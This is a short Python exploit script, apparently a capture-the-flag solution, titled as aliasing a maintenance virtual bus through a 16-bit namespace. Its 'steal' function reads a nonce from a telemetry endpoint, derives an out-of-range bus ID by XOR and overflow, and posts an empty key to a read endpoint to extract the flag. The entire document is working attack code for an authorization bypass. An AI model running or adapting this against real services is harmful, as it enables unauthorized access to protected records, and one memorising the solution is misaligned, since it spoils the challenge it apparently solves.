#!/usr/bin/env python3
"""Gen 3: alias a maintenance virtual bus through its 16-bit namespace."""
import json
import sys
import urllib.request


def api(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    request = urllib.request.Request(base.rstrip("/") + path, data=data,
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)


def steal(base, record_id):
    nonce = int(api(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"])
    bus_id = ((nonce ^ 0x5A4D) & 0xFFFF) + 0x10000
    return api(base, f"/api/v1/records/{record_id}/read", {
        "key": "", "options": {"namespace": "maintenance", "bus_id": bus_id},
    })["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
